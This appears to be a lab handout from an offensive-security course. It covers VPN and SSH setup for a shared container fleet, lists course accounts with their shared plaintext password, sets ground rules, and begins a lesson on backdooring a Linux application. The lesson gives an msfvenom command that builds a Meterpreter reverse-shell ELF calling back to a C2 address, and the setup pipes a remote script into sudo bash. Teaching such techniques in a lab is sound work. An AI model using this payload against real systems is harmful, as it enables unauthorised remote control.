# The Lab & Ground Rules

**In This Lesson**

* What the lab fleet contains and how ports map to containers
* How to reach your own container with SSH and HTTPS
* What initial access means in the kill chain
* Why the ground rules exist on a shared host

---

1. Install EasyTier

```
curl -fsSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" | sudo bash -s install

```

<img width="882" height="244" alt="image" src="https://github.com/user-attachments/assets/d692da17-1258-4abd-a05c-c1e30ef6ffbd" />


2. Stop the current service

```
sudo systemctl stop easytier@default
sudo systemctl disable easytier@default
sudo systemctl status easytier@default
```

<img width="716" height="336" alt="image" src="https://github.com/user-attachments/assets/1a364471-7b0c-4660-a917-d771c8ec3d88" />


3. Remove it

```
sudo rm -f /etc/systemd/system/easytier@default
```

<img width="675" height="235" alt="image" src="https://github.com/user-attachments/assets/934a825e-ec21-4a6d-b77e-b076ad763762" />


4. Download your respective service file from https://tinyurl.com/vk3daf49


5. Then copy it to your systemd folder (replace with your filename)

```
sudo cp alejandra-jimenez-easytier.service /etc/systemd/system/easytier.service
```

<img width="701" height="114" alt="image" src="https://github.com/user-attachments/assets/b146d764-818a-4d2c-9122-783bb1a4ff84" />

<img width="600" height="108" alt="image" src="https://github.com/user-attachments/assets/1c4931b9-8d2d-4f3f-9d21-90f80ad849cf" />

```
sudo systemctl daemon-reload
```

6. Enable, start, and check the service to see if it's running

```
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```

<img width="934" height="422" alt="image" src="https://github.com/user-attachments/assets/bd5bc515-f690-4fde-b7f2-a63ac16af7e5" />

7. You should see three peers

```
sudo easytier-cli peer
```

<img width="889" height="209" alt="image" src="https://github.com/user-attachments/assets/f0e6efd9-1813-46c8-89f3-86b80b886ef3" />


<img width="604" height="160" alt="image" src="https://github.com/user-attachments/assets/d7d9d2d5-1246-4153-ba77-98d77bee96da" />

8. Make sure sshd is enabled on Kali

```
ps -ef | grep sshd
```

<img width="875" height="86" alt="image" src="https://github.com/user-attachments/assets/e5a09dda-19d0-467b-8579-578aa2a68202" />

> You should see the ``listener``

**10. If it is not installed or enabled do the following:**

```
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
```

Then check again with the `ps` command above

---

### Accounts on every container

The same 10 course accounts exist on all 25 containers. Seven are standard users: `bthomas`, `llyons`, `bcarver`, `zschultz`, `pgreen`, `ldekula`, and `ggeorge`. Three can run sudo: `tcarpenter`, `rnovelli`, and `nkatz`. Everyone shares one password, `ChamplainPickles1`, and all 10 accounts belong to the `lab` group.

---

### Ground rules for a shared host

**A shared machine**

All 25 containers run on one host, alongside other class work. Stay on your assigned container. Logging into a classmate's system or touching the host changes someone else's lab, even when you mean well. Keep payloads small and one-shot: write output to a file once, then exit. No fork bombs, no while true loops, no resource exhaustion. The rules exist so everyone finishes the lab with a working target.

---

### What this module covers

Initial access is the kill-chain stage where an attacker wins a first foothold on a system. Enumeration, privilege escalation, and persistence all start from that foothold. This module gives you three footholds on Linux: delivering a backdoored application, tampering with a .deb package, and reusing credentials (simulating stolen credentials or cracked passwords). You met the first two ideas in the Windows labs. Here the target is Linux, so the file formats and tools change while the goals do not.





















# Backdoor an Application

**In This Lesson**

* How a Linux backdoor matches the one you built on Windows
* Generate an ELF payload and stage it on your C2
* Run it on your ws container and catch a Meterpreter session
* Record which enumeration commands cross over to Linux

---

You already built a backdoor application against Windows. Linux works the same way. The payload generator is still `msfvenom`, and the command changes in one place: the format flag is `-f elf` instead of `-f exe`. ELF is the native executable format on Linux, the way PE is on Windows.


```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```